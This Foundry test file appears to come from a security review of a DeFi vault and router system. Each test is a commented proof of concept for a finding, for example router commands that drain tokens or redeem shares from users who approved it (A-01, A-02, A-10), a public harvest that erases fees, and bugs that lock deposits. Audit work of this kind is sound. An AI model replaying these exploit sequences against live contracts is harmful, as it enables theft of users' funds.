// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC4626} from "@openzeppelin/contracts/token/ERC20/extensions/ERC4626.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {DataTypes} from "../../contracts/interfaces/aave/v3/DataTypes.sol";
import {IStrategy} from "../../contracts/interfaces/core/IStrategy.sol";
import {IVault} from "../../contracts/interfaces/core/IVault.sol";
import {IWETH} from "../../contracts/interfaces/tokens/IWETH.sol";
import {Vault} from "../../contracts/core/Vault.sol";
import {MultiStrategyVault} from "../../contracts/core/MultiStrategyVault.sol";
import {VaultRouter} from "../../contracts/core/VaultRouter.sol";
import {Command} from "../../contracts/core/MultiCommand.sol";
import {StrategySupplyAAVEv3} from "../../contracts/core/strategies/StrategySupplyAAVEv3.sol";
import {StrategySupplyERC4626} from "../../contracts/core/strategies/StrategySupplyERC4626.sol";
import {WETH} from "../../contracts/mocks/WETH.sol";

contract RA_Token is ERC20 {
    uint8 private _d;
    constructor(string memory n, uint8 d_) ERC20(n, n) { _d = d_; }
    function decimals() public view override returns (uint8) { return _d; }
    function mint(address to, uint256 a) external { _mint(to, a); }
    function burn(address from, uint256 a) external { _burn(from, a); }
}

/// USDT-style token: transfer / transferFrom / approve return nothing.
contract RA_NoRetToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    uint8 public decimals = 6;
    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function approve(address s, uint256 a) external { allowance[msg.sender][s] = a; }
    function transfer(address to, uint256 a) external { balanceOf[msg.sender] -= a; balanceOf[to] += a; }
    function transferFrom(address f, address to, uint256 a) external {
        allowance[f][msg.sender] -= a; balanceOf[f] -= a; balanceOf[to] += a;
    }
}

/// Minimal AAVE v3 pool: 1:1 aToken with the asset's decimals.
contract RA_AavePool {
    RA_Token public aToken;
    IERC20 public asset;
    constructor(RA_Token asset_) {
        asset = IERC20(address(asset_));
        aToken = new RA_Token("aT", asset_.decimals());
    }
    function supply(address, uint256 amount, address onBehalf, uint16) external {
        asset.transferFrom(msg.sender, address(this), amount);
        aToken.mint(onBehalf, amount);
    }
    function withdraw(address, uint256 amount, address to) external returns (uint256) {
        aToken.burn(msg.sender, amount); // reverts if caller lacks aTokens
        asset.transfer(to, amount);
        return amount;
    }
    function getReserveData(address) external view returns (DataTypes.ReserveData memory d) {
        d.aTokenAddress = address(aToken);
    }
    /// interest accrual: aToken balance grows and pool holds the backing
    function accrue(address who, uint256 amount) external {
        aToken.mint(who, amount);
        RA_Token(address(asset)).mint(address(this), amount);
    }
}

contract RA_ERC4626 is ERC4626 {
    constructor(IERC20 a) ERC4626(a) ERC20("u4626", "u4626") {}
}

/// Simple pass-through strategy (test double) holding the asset 1:1.
contract RA_HoldStrategy is IStrategy {
    address public immutable assetA;
    address public owner;
    constructor(address a) { assetA = a; owner = msg.sender; }
    function setOwner(address o) external { owner = o; }
    function deploy(uint256 amount) external returns (uint256) {
        RA_NoRetToken(assetA).transferFrom(msg.sender, address(this), amount);
        return amount;
    }
    function harvest() external pure returns (int256) { return 0; }
    function undeploy(uint256 amount) external returns (uint256) {
        RA_NoRetToken(assetA).transfer(msg.sender, amount);
        return amount;
    }
    function totalAssets() external view returns (uint256) { return RA_NoRetToken(assetA).balanceOf(address(this)); }
    function asset() external view returns (address) { return assetA; }
}

contract ReviewA is Test {
    address admin = address(0xA11CE);
    address alice = address(0xA1);
    address bob = address(0xB0B);
    address attacker = address(0xBAD);
    address feeRecv = address(0xFEE);
    WETH weth;

    function setUp() public {
        weth = new WETH();
    }

    // ---------- helpers ----------
    function _vault(address asset_, IStrategy s) internal returns (Vault v) {
        Vault impl = new Vault();
        bytes memory init = abi.encodeCall(Vault.initialize, (admin, "bV", "bV", asset_, s, address(weth)));
        v = Vault(payable(address(new ERC1967Proxy(address(impl), init))));
    }

    function _multi(address asset_, IStrategy[] memory s, uint16[] memory w) internal returns (MultiStrategyVault v) {
        MultiStrategyVault impl = new MultiStrategyVault();
        bytes memory init = abi.encodeCall(
            MultiStrategyVault.initialize,
            (admin, "mV", "mV", asset_, s, w, address(weth))
        );
        v = MultiStrategyVault(payable(address(new ERC1967Proxy(address(impl), init))));
    }

    function _router() internal returns (VaultRouter r) {
        VaultRouter impl = new VaultRouter();
        bytes memory init = abi.encodeCall(VaultRouter.initialize, (admin, IWETH(address(weth))));
        r = VaultRouter(payable(address(new ERC1967Proxy(address(impl), init))));
    }

    function _aaveVault(uint8 dec) internal returns (RA_Token t, RA_AavePool pool, StrategySupplyAAVEv3 s, Vault v) {
        t = new RA_Token("T", dec);
        pool = new RA_AavePool(t);
        s = new StrategySupplyAAVEv3(address(this), address(t), address(pool));
        v = _vault(address(t), IStrategy(address(s)));
        s.transferOwnership(address(v));
    }

    function _harvestCmd() internal pure returns (IVault.RebalanceCommand[] memory c) {
        c = new IVault.RebalanceCommand[](1);
        c[0] = IVault.RebalanceCommand({action: 1, data: ""});
    }

    // =====================================================================
    // A-01: VaultRouter PULL_TOKEN_FROM / PUSH_TOKEN_FROM take tokens from any
    // address that approved the router; the caller is never bound to `from`.
    // =====================================================================
    function test_A01_router_pullTokenFrom_steals_approval() public {
        VaultRouter r = _router();
        RA_Token t = new RA_Token("T", 18);
        t.mint(alice, 100e18);
        vm.prank(alice);
        t.approve(address(r), type(uint256).max); // alice approves router for her own future use

        Command[] memory c = new Command[](2);
        c[0] = Command({action: 0x03, data: abi.encode(address(t), alice, uint256(100e18))});
        c[1] = Command({action: 0x06, data: abi.encode(address(t), attacker)});
        vm.prank(attacker);
        r.execute(c);
        assertEq(t.balanceOf(attacker), 100e18);
        assertEq(t.balanceOf(alice), 0);
    }

    function test_A01b_router_pushTokenFrom_steals_approval() public {
        VaultRouter r = _router();
        RA_Token t = new RA_Token("T", 18);
        t.mint(alice, 50e18);
        vm.prank(alice);
        t.approve(address(r), type(uint256).max);

        Command[] memory c = new Command[](1);
        c[0] = Command({action: 0x05, data: abi.encode(address(t), alice, attacker, uint256(50e18))});
        vm.prank(attacker);
        r.execute(c);
        assertEq(t.balanceOf(attacker), 50e18);
    }

    // =====================================================================
    // A-02: VaultRouter ERC4626_VAULT_REDEEM / WITHDRAW pass an arbitrary
    // `owner`: anyone redeems the shares of a user who approved the router.
    // =====================================================================
    function test_A02_router_redeem_steals_shares() public {
        (RA_Token t, , , Vault v) = _aaveVault(18);
        VaultRouter r = _router();
        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        uint256 shares = v.deposit(100e18, alice);
        v.approve(address(r), type(uint256).max); // needed to redeem through the router
        vm.stopPrank();

        Command[] memory c = new Command[](1);
        c[0] = Command({action: 0x12, data: abi.encode(address(v), shares, attacker, alice)});
        vm.prank(attacker);
        r.execute(c);
        assertEq(v.balanceOf(alice), 0);
        assertGt(t.balanceOf(attacker), 98e18); // 100e18 minus 1% withdrawal fee (fee receiver unset -> no fee)
    }

    // =====================================================================
    // A-03: StrategySupplyBase.harvest has no caller check (deploy/undeploy are
    // onlyOwner; StrategyLeverage.harvest is onlyOwner). Anyone resets
    // _deployedAmount to the current balance and the vault's next harvest sees
    // no profit: the performance fee is never minted.
    // =====================================================================
    function test_A03_public_harvest_erases_performance_fee() public {
        (RA_Token t, RA_AavePool pool, StrategySupplyAAVEv3 s, Vault v) = _aaveVault(18);
        vm.startPrank(admin);
        v.setFeeReceiver(feeRecv);
        v.setPerformanceFee(1e8); // 10%
        vm.stopPrank();
        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        v.deposit(100e18, alice);
        vm.stopPrank();

        pool.accrue(address(s), 10e18); // 10% yield

        // control: what the vault would charge
        uint256 snap = vm.snapshot();
        vm.prank(admin);
        v.rebalance(_harvestCmd());
        uint256 feeSharesHonest = v.balanceOf(feeRecv);
        assertGt(feeSharesHonest, 0);
        vm.revertTo(snap);

        // attacker (any address) front-runs the keeper
        vm.prank(attacker);
        s.harvest();
        vm.prank(admin);
        v.rebalance(_harvestCmd());
        assertEq(v.balanceOf(feeRecv), 0, "performance fee erased by outsider");
    }

    // =====================================================================
    // A-04: StrategySupplyBase.undeploy never lowers _deployedAmount. After
    // any withdrawal the next harvest reports a loss equal to the withdrawn
    // amount and real profit escapes the performance fee.
    // =====================================================================
    function test_A04_undeploy_keeps_deployedAmount_profit_unfeed() public {
        (RA_Token t, RA_AavePool pool, StrategySupplyAAVEv3 s, Vault v) = _aaveVault(18);
        vm.startPrank(admin);
        v.setFeeReceiver(feeRecv);
        v.setPerformanceFee(1e8);
        v.setWithdrawalFee(0);
        vm.stopPrank();
        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        uint256 sh = v.deposit(100e18, alice);
        v.redeem(sh / 2, alice, alice);
        vm.stopPrank();

        pool.accrue(address(s), 5e18); // real profit of 5e18 on 50e18

        // the strategy reports a loss despite real profit
        vm.prank(address(v));
        int256 change = s.harvest();
        assertLt(change, 0);
        assertEq(change, -45e18);
        assertEq(v.balanceOf(feeRecv), 0);
    }

    // =====================================================================
    // A-05: StrategySupplyAAVEv3._getBalance rescales the aToken balance to 18
    // decimals while deploy/undeploy amounts stay in asset decimals. For a 6
    // decimal asset (USDC) totalAssets is 1e12x too high and every withdrawal
    // reverts: deposits are locked.
    // =====================================================================
    function test_A05_aave_supply_6dec_inflates_and_locks() public {
        (RA_Token t, , , Vault v) = _aaveVault(6);
        t.mint(alice, 100e6);
        vm.startPrank(alice);
        t.approve(address(v), 100e6);
        uint256 sh = v.deposit(100e6, alice);
        assertEq(v.totalAssets(), 100e18); // deposited 100e6
        vm.expectRevert();
        v.redeem(sh, alice, alice);
        vm.expectRevert();
        v.redeem(sh / 10, alice, alice);
        vm.stopPrank();
        assertEq(t.balanceOf(alice), 0);
    }

    // =====================================================================
    // A-06: StrategySupplyERC4626 returns shares where assets are expected
    // (deposit() return, withdraw() return, balanceOf as balance) and
    // StrategySupplyBase.undeploy returns the requested amount, not what was
    // received. When the target vault's share price is not 1, depositors are
    // under-credited and withdrawals revert.
    // =====================================================================
    function test_A06_erc4626_strategy_share_asset_mixup() public {
        RA_Token t = new RA_Token("T", 18);
        RA_ERC4626 target = new RA_ERC4626(IERC20(address(t)));
        // target vault has accrued yield: price 2 assets/share
        t.mint(bob, 100e18);
        vm.startPrank(bob);
        t.approve(address(target), 100e18);
        target.deposit(100e18, bob);
        vm.stopPrank();
        t.mint(address(target), 100e18);

        StrategySupplyERC4626 s = new StrategySupplyERC4626(address(this), address(t), address(target));
        Vault v = _vault(address(t), IStrategy(address(s)));
        s.transferOwnership(address(v));
        vm.prank(admin);
        v.setWithdrawalFee(0);

        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        uint256 sh = v.deposit(100e18, alice);
        // vault reports half of what was deposited
        assertApproxEqAbs(v.totalAssets(), 50e18, 1);
        assertApproxEqAbs(v.convertToAssets(sh), 50e18, 1);
        // and the full redeem reverts: strategy sends 25e18 but reports 50e18
        vm.expectRevert();
        v.redeem(sh, alice, alice);
        vm.stopPrank();
    }

    // =====================================================================
    // A-07: MultiStrategy._deallocateAssets calls undeploy(0) on any strategy
    // whose totalAssets is 0 (e.g. one just added with addStrategy, weight 0)
    // and StrategySupplyBase.undeploy(0) reverts: every withdrawal reverts.
    // =====================================================================
    function test_A07_zero_asset_strategy_blocks_withdrawals() public {
        RA_Token t = new RA_Token("T", 18);
        RA_AavePool p1 = new RA_AavePool(t);
        RA_AavePool p2 = new RA_AavePool(t);
        StrategySupplyAAVEv3 s1 = new StrategySupplyAAVEv3(address(this), address(t), address(p1));
        StrategySupplyAAVEv3 s2 = new StrategySupplyAAVEv3(address(this), address(t), address(p2));
        IStrategy[] memory ss = new IStrategy[](1);
        ss[0] = IStrategy(address(s1));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        MultiStrategyVault v = _multi(address(t), ss, w);
        s1.transferOwnership(address(v));
        s2.transferOwnership(address(v));

        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        uint256 sh = v.deposit(100e18, alice);
        vm.stopPrank();

        vm.prank(admin);
        v.addStrategy(IStrategy(address(s2))); // documented manager action, weight 0

        vm.prank(alice);
        vm.expectRevert(); // ZeroAmount from s2.undeploy(0)
        v.redeem(sh / 2, alice, alice);
    }

    // =====================================================================
    // A-08: MultiStrategy.addStrategy never approves the vault asset to the
    // new strategy (initialize does). Once it gets a weight, every deposit
    // reverts.
    // =====================================================================
    function test_A08_addStrategy_without_approval_blocks_deposits() public {
        RA_Token t = new RA_Token("T", 18);
        RA_AavePool p1 = new RA_AavePool(t);
        RA_AavePool p2 = new RA_AavePool(t);
        StrategySupplyAAVEv3 s1 = new StrategySupplyAAVEv3(address(this), address(t), address(p1));
        StrategySupplyAAVEv3 s2 = new StrategySupplyAAVEv3(address(this), address(t), address(p2));
        IStrategy[] memory ss = new IStrategy[](1);
        ss[0] = IStrategy(address(s1));
        uint16[] memory w = new uint16[](1);
        w[0] = 10000;
        MultiStrategyVault v = _multi(address(t), ss, w);
        s1.transferOwnership(address(v));
        s2.transferOwnership(address(v));

        vm.startPrank(admin);
        v.addStrategy(IStrategy(address(s2)));
        uint16[] memory w2 = new uint16[](2);
        w2[0] = 5000;
        w2[1] = 5000;
        v.setWeights(w2);
        vm.stopPrank();
        assertEq(t.allowance(address(v), address(s2)), 0);

        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        vm.expectRevert(); // s2.deploy: transferFrom without allowance
        v.deposit(100e18, alice);
        vm.stopPrank();
    }

    // =====================================================================
    // A-09: the per-wallet max deposit checks msg.sender's balance, not the
    // receiver's: any depositor exceeds it by depositing to a receiver.
    // =====================================================================
    function test_A09_maxDeposit_bypass_via_receiver() public {
        (RA_Token t, , , Vault v) = _aaveVault(18);
        vm.prank(admin);
        v.setMaxDeposit(10e18);
        t.mint(alice, 30e18);
        vm.startPrank(alice);
        t.approve(address(v), 30e18);
        v.deposit(10e18, bob);
        v.deposit(10e18, bob);
        v.deposit(10e18, bob);
        vm.stopPrank();
        assertEq(v.convertToAssets(v.balanceOf(bob)), 30e18); // 3x the per-wallet cap
    }

    // =====================================================================
    // A-10: VaultRouter has UNWRAP_ETH but no command that sends ETH out, so
    // unwrapped ETH (and any unused msg.value) stays in the router and the
    // next caller takes it with WRAP_ETH + SWEEP_TOKENS.
    // =====================================================================
    function test_A10_router_unwrapped_eth_stolen() public {
        VaultRouter r = _router();
        vm.deal(alice, 1e18);
        vm.startPrank(alice);
        weth.deposit{value: 1e18}();
        weth.approve(address(r), 1e18);
        Command[] memory c = new Command[](2);
        c[0] = Command({action: 0x02, data: abi.encode(address(weth), uint256(1e18))});
        c[1] = Command({action: 0x08, data: abi.encode(uint256(1e18))});
        r.execute(c);
        vm.stopPrank();
        assertEq(address(r).balance, 1e18); // alice never receives her ETH
        assertEq(alice.balance, 0);

        Command[] memory c2 = new Command[](2);
        c2[0] = Command({action: 0x07, data: abi.encode(uint256(1e18))});
        c2[1] = Command({action: 0x06, data: abi.encode(address(weth), attacker)});
        vm.prank(attacker);
        r.execute(c2);
        assertEq(weth.balanceOf(attacker), 1e18);
    }

    // =====================================================================
    // A-12: Vault / MultiStrategyVault claim ERC4626 (README EIP checklist)
    // but maxDeposit/maxMint return uint max while paused or capped, and
    // withdraw(assets) delivers less than `assets` (fee taken from it) while
    // previewWithdraw ignores the fee.
    // =====================================================================
    function test_A12_erc4626_noncompliance() public {
        (RA_Token t, , , Vault v) = _aaveVault(18);
        vm.startPrank(admin);
        v.setFeeReceiver(feeRecv); // withdrawal fee default 1%
        v.setMaxDeposit(10e18);
        vm.stopPrank();
        // capped: maxDeposit still says unlimited, a deposit above the cap reverts
        assertEq(v.maxDeposit(alice), type(uint256).max);
        t.mint(alice, 100e18);
        vm.startPrank(alice);
        t.approve(address(v), 100e18);
        vm.expectRevert();
        v.deposit(11e18, alice);
        v.deposit(10e18, alice);
        // withdraw(assets) burns previewWithdraw(assets) shares but pays assets - 1%
        uint256 before = t.balanceOf(alice);
        uint256 shPrev = v.previewWithdraw(5e18);
        uint256 shBefore = v.balanceOf(alice);
        uint256 ret = v.withdraw(5e18, alice, alice);
        uint256 shBurned = shBefore - v.balanceOf(alice);
        assertEq(shBurned, shPrev);
        assertLt(t.balanceOf(alice) - before, 5e18); // paid 4.95e18 for a 5e18 withdraw
        // and withdraw() returns the net assets, not the shares burned
        assertEq(ret, t.balanceOf(alice) - before);
        assertTrue(ret != shBurned);
        vm.stopPrank();
        // paused: maxDeposit still unlimited, deposit reverts
        vm.prank(admin);
        v.pause();
        assertEq(v.maxDeposit(alice), type(uint256).max);
        assertEq(v.maxMint(alice), type(uint256).max);
        vm.prank(alice);
        vm.expectRevert();
        v.deposit(1e18, alice);
    }

    // seen-low probe: PULL_TOKEN is matched on the full action word, so it
    // cannot take an input mapping (the other commands can).
    function test_SEEN_pullToken_with_mapping_rejected() public {
        VaultRouter r = _router();
        RA_Token t = new RA_Token("T", 18);
        t.mint(alice, 1e18);
        vm.startPrank(alice);
        t.approve(address(r), 1e18);
        Command[] memory c = new Command[](1);
        c[0] = Command({action: uint256(0x02) | (uint256(1) << 32), data: abi.encode(address(t), uint256(1e18))});
        vm.expectRevert();
        r.execute(c);
        vm.stopPrank();
    }

    // =====================================================================
    // A-11: VaultBase._redeemInternal pays out with IERC20.transfer and an
    // implicit bool decode. For an asset with no return value (USDT; README:
    // "Missing return values: In scope") every withdrawal reverts while
    // deposits (safeTransferFrom) succeed: funds locked.
    // =====================================================================
    function test_A11_noreturn_token_withdraw_reverts() public {
        RA_NoRetToken t = new RA_NoRetToken();
        RA_HoldStrategy s = new RA_HoldStrategy(address(t));
        Vault v = _vault(address(t), IStrategy(address(s)));
        t.mint(alice, 100e6);
        vm.startPrank(alice);
        t.approve(address(v), 100e6);
        uint256 sh = v.deposit(100e6, alice);
        assertEq(sh, 100e6);
        vm.expectRevert();
        v.redeem(sh, alice, alice);
        vm.stopPrank();
        assertEq(t.balanceOf(alice), 0);
    }
}
